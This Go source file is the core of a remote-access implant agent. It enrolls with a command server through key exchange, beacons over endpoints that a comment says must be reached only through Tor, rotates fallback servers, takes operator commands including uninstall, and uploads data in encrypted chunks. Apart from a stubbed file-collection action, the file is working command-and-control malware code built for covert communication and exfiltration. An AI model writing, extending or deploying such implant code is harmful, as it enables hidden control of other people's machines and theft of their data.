package implant

import (
	"context"
	"crypto/rand"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"sync"
	"time"
)

const (
	StateNew          = "new"
	StateConnected    = "connected"
	StateReconnecting = "reconnecting"
	StateUninstalled  = "uninstalled"
)

// Transport exchanges one bounded request frame with the configured endpoint.
// Implementations must route through Tor-only egress (no direct dial fallback).
type Transport interface {
	Exchange(ctx context.Context, endpoint string, request []byte) ([]byte, error)
}

// Agent is the in-process implant core: enrollment, authenticated envelopes,
// replay protection, heartbeat, bounded command/result, chunk upload, resume
// and operator uninstall. It logs only safe IDs/types/sequences.
type Agent struct {
	mu        sync.Mutex
	cfg       Config
	identity  KeyPair
	transport Transport
	rotator   *EndpointRotator
	logger    func(string)
	clock     func() time.Time

	sessionID  string
	sessionKey []byte
	seqOut     uint64
	replay     *ReplayWindow
	state      string
	started    time.Time
	lastAck    uint64
}

func NewAgent(cfg Config, transport Transport, identity *KeyPair, logger func(string)) (*Agent, error) {
	if err := cfg.Validate(); err != nil {
		return nil, err
	}
	if transport == nil {
		return nil, errors.New("implant: transport is required")
	}
	var kp KeyPair
	if identity != nil {
		if len(identity.Private) != KeySize || len(identity.Public) != KeySize {
			return nil, errors.New("implant: invalid identity key pair")
		}
		kp = KeyPair{Private: append([]byte(nil), identity.Private...), Public: append([]byte(nil), identity.Public...)}
	} else {
		generated, err := GenerateIdentity()
		if err != nil {
			return nil, err
		}
		kp = generated
	}
	var rot *EndpointRotator
	if len(cfg.Endpoints) > 0 {
		var err error
		rot, err = NewEndpointRotator(cfg.Endpoints)
		if err != nil {
			return nil, err
		}
	}
	return &Agent{
		cfg: cfg, identity: kp, transport: transport, rotator: rot, logger: logger,
		clock:  func() time.Time { return time.Now().UTC() },
		replay: NewReplayWindow(), state: StateNew, started: time.Now().UTC(),
	}, nil
}

func (a *Agent) logf(format string, args ...any) {
	if a != nil && a.logger != nil {
		a.logger(fmt.Sprintf(format, args...))
	}
}

func (a *Agent) State() string {
	if a == nil {
		return ""
	}
	a.mu.Lock()
	defer a.mu.Unlock()
	return a.state
}

func (a *Agent) SessionID() string {
	if a == nil {
		return ""
	}
	a.mu.Lock()
	defer a.mu.Unlock()
	return a.sessionID
}

func (a *Agent) endpoint() (string, error) {
	if a.rotator == nil {
		return "", errors.New("implant: no configured endpoint")
	}
	ep := a.rotator.Current()
	if ep == "" {
		return "", errors.New("implant: no configured endpoint")
	}
	return ep, nil
}

// Enroll authenticates with the single-use enrollment token, performs X25519
// key exchange and installs the session key. The token is never stored or
// logged.
func (a *Agent) Enroll(ctx context.Context, token string) error {
	a.mu.Lock()
	defer a.mu.Unlock()
	if a.state == StateUninstalled {
		return errors.New("implant: agent is uninstalled")
	}
	if token == "" {
		return errors.New("implant: enrollment token is required")
	}
	ep, err := a.endpoint()
	if err != nil {
		return err
	}
	nonceRaw := make([]byte, enrollmentNonceBytes)
	if _, err := rand.Read(nonceRaw); err != nil {
		return err
	}
	nonce := base64.RawStdEncoding.EncodeToString(nonceRaw)
	req := EnrollmentRequest{
		ImplantID: a.cfg.ImplantID, Platform: a.cfg.Platform, Architecture: a.cfg.Architecture,
		PublicKey: base64.RawStdEncoding.EncodeToString(a.identity.Public),
		Nonce:     nonce, Token: token,
	}
	raw, err := json.Marshal(req)
	if err != nil {
		return err
	}
	defer zeroBytes(raw)
	respRaw, err := a.transport.Exchange(ctx, ep, raw)
	if err != nil {
		a.logf("enroll transport failed endpoint=%s", ep)
		return err
	}
	resp, err := DecodeEnrollmentResponse(respRaw)
	if err != nil {
		a.logf("enroll rejected")
		return err
	}
	key, err := CompleteEnrollment(a.identity.Private, resp, token, nonce)
	if err != nil {
		a.logf("enroll key exchange failed")
		return err
	}
	if len(a.sessionKey) > 0 {
		zeroBytes(a.sessionKey)
	}
	a.sessionKey = key
	a.sessionID = resp.SessionID
	a.seqOut = 0
	a.replay = NewReplayWindow()
	a.state = StateConnected
	a.started = a.clock()
	a.logf("enroll connected session=%s", a.sessionID)
	return nil
}

func (a *Agent) openReplay(raw []byte) (Envelope, []byte, error) {
	if len(a.sessionKey) != KeySize || a.sessionID == "" {
		return Envelope{}, nil, errors.New("implant: agent is not enrolled")
	}
	env, plain, err := OpenEnvelope(a.sessionKey, raw, a.cfg.MaxMessageBytes)
	if err != nil {
		return env, nil, err
	}
	if env.SessionID != a.sessionID {
		return env, nil, errors.New("implant: envelope session mismatch")
	}
	if !a.replay.Accept(env.Seq) {
		return env, nil, errors.New("implant: replay or stale envelope rejected")
	}
	return env, plain, nil
}

func (a *Agent) nextSeqLocked() uint64 {
	a.seqOut++
	return a.seqOut
}

// Heartbeat sends an authenticated heartbeat and verifies the sealed ack.
func (a *Agent) Heartbeat(ctx context.Context) error {
	a.mu.Lock()
	defer a.mu.Unlock()
	if a.state != StateConnected {
		return errors.New("implant: agent is not connected")
	}
	ep, err := a.endpoint()
	if err != nil {
		return err
	}
	seq := a.nextSeqLocked()
	hb := HeartbeatPayload{
		ImplantID: a.cfg.ImplantID, SessionID: a.sessionID,
		UptimeSeconds: int64(a.clock().Sub(a.started).Seconds()),
	}
	raw, err := SealEnvelope(a.sessionKey, EnvHeartbeat, a.sessionID, seq, a.cfg.MaxMessageBytes, hb)
	if err != nil {
		return err
	}
	respRaw, err := a.transport.Exchange(ctx, ep, raw)
	if err != nil {
		a.logf("heartbeat transport failed seq=%d", seq)
		return err
	}
	env, plain, err := a.openReplay(respRaw)
	if err != nil {
		return err
	}
	if env.Type != EnvAck {
		return errors.New("implant: heartbeat response is not ack")
	}
	ack, err := DecodeAck(plain)
	if err != nil {
		return err
	}
	if ack.SessionID != a.sessionID {
		return errors.New("implant: ack session mismatch")
	}
	a.lastAck = env.Seq
	a.logf("heartbeat ok seq=%d", seq)
	return nil
}

// Resume rotates to the next fallback endpoint and proves the existing sealed
// session key across reconnect. The replay window is preserved.
func (a *Agent) Resume(ctx context.Context) error {
	a.mu.Lock()
	defer a.mu.Unlock()
	if len(a.sessionKey) != KeySize || a.sessionID == "" {
		return errors.New("implant: agent is not enrolled")
	}
	if a.rotator != nil {
		a.rotator.Next()
	}
	ep, err := a.endpoint()
	if err != nil {
		return err
	}
	a.state = StateReconnecting
	seq := a.nextSeqLocked()
	payload := ResumePayload{
		ImplantID: a.cfg.ImplantID, SessionID: a.sessionID,
		LastSeq: a.replay.Highest(),
	}
	raw, err := SealEnvelope(a.sessionKey, EnvResume, a.sessionID, seq, a.cfg.MaxMessageBytes, payload)
	if err != nil {
		a.state = StateConnected
		return err
	}
	respRaw, err := a.transport.Exchange(ctx, ep, raw)
	if err != nil {
		a.logf("resume transport failed seq=%d", seq)
		return err
	}
	env, plain, err := a.openReplay(respRaw)
	if err != nil {
		return err
	}
	if env.Type != EnvAck {
		return errors.New("implant: resume response is not ack")
	}
	ack, err := DecodeAck(plain)
	if err != nil || ack.SessionID != a.sessionID {
		return errors.New("implant: resume ack invalid")
	}
	a.state = StateConnected
	a.logf("resume ok session=%s seq=%d", a.sessionID, seq)
	return nil
}

// SendCommand sends a bounded command envelope and verifies the sealed result.
func (a *Agent) SendCommand(ctx context.Context, cmd CommandPayload) (ResultPayload, error) {
	var zero ResultPayload
	a.mu.Lock()
	defer a.mu.Unlock()
	if a.state != StateConnected {
		return zero, errors.New("implant: agent is not connected")
	}
	if err := cmd.Validate(); err != nil {
		return zero, err
	}
	ep, err := a.endpoint()
	if err != nil {
		return zero, err
	}
	seq := a.nextSeqLocked()
	raw, err := SealEnvelope(a.sessionKey, EnvCommand, a.sessionID, seq, a.cfg.MaxMessageBytes, cmd)
	if err != nil {
		return zero, err
	}
	respRaw, err := a.transport.Exchange(ctx, ep, raw)
	if err != nil {
		return zero, err
	}
	env, plain, err := a.openReplay(respRaw)
	if err != nil {
		return zero, err
	}
	if env.Type != EnvResult {
		return zero, errors.New("implant: command response is not result")
	}
	res, err := DecodeResult(plain)
	if err != nil {
		return zero, err
	}
	if res.CommandID != cmd.CommandID {
		return zero, errors.New("implant: result command_id mismatch")
	}
	a.logf("command result command=%s status=%s", cmd.CommandID, res.Status)
	return res, nil
}

// HandleIncoming authenticates an inbound command envelope with replay checks.
func (a *Agent) HandleIncoming(raw []byte) (CommandPayload, error) {
	a.mu.Lock()
	defer a.mu.Unlock()
	var zero CommandPayload
	env, plain, err := a.openReplay(raw)
	if err != nil {
		return zero, err
	}
	if env.Type != EnvCommand {
		return zero, errors.New("implant: incoming envelope is not command")
	}
	cmd, err := DecodeCommand(plain)
	if err != nil {
		return zero, err
	}
	a.logf("command received id=%s action=%s", cmd.CommandID, cmd.Action)
	return cmd, nil
}

// DispatchCommand executes the local allowlisted command set. Destructive host
// execution is not part of the Task 2 protocol core.
func (a *Agent) DispatchCommand(cmd CommandPayload) (ResultPayload, error) {
	var zero ResultPayload
	if err := cmd.Validate(); err != nil {
		return zero, err
	}
	switch cmd.Action {
	case "ping":
		return ResultPayload{CommandID: cmd.CommandID, Status: "ok", Output: "pong"}, nil
	case "uninstall":
		a.mu.Lock()
		a.state = StateUninstalled
		if len(a.sessionKey) > 0 {
			zeroBytes(a.sessionKey)
			a.sessionKey = nil
		}
		a.mu.Unlock()
		a.logf("uninstall complete")
		return ResultPayload{CommandID: cmd.CommandID, Status: "ok", Output: "uninstalled"}, nil
	case "collect_file":
		return zero, errors.New("implant: collect_file requires an assigned-target session collector")
	default:
		return zero, errors.New("implant: unsupported command action")
	}
}

// SendChunks chunks data and sends each bounded encrypted chunk envelope.
func (a *Agent) SendChunks(ctx context.Context, transferID string, data []byte, chunkSize int) error {
	a.mu.Lock()
	defer a.mu.Unlock()
	if a.state != StateConnected {
		return errors.New("implant: agent is not connected")
	}
	ep, err := a.endpoint()
	if err != nil {
		return err
	}
	chunks, err := ChunkFile(transferID, data, chunkSize, maxChunkCount)
	if err != nil {
		return err
	}
	for _, chunk := range chunks {
		seq := a.nextSeqLocked()
		raw, err := SealEnvelope(a.sessionKey, EnvChunk, a.sessionID, seq, a.cfg.MaxMessageBytes, chunk)
		if err != nil {
			return err
		}
		respRaw, err := a.transport.Exchange(ctx, ep, raw)
		if err != nil {
			return err
		}
		if len(respRaw) > 0 {
			env, plain, err := a.openReplay(respRaw)
			if err != nil {
				return err
			}
			if env.Type != EnvAck {
				return errors.New("implant: chunk response is not ack")
			}
			if _, err := DecodeAck(plain); err != nil {
				return err
			}
		}
	}
	a.logf("chunks sent transfer=%s count=%d", transferID, len(chunks))
	return nil
}

// Zero wipes session key material; the agent becomes disconnected.
func (a *Agent) Zero() {
	if a == nil {
		return
	}
	a.mu.Lock()
	defer a.mu.Unlock()
	if len(a.sessionKey) > 0 {
		zeroBytes(a.sessionKey)
	}
	a.sessionKey = nil
	zeroBytes(a.identity.Private)
	a.state = StateUninstalled
}
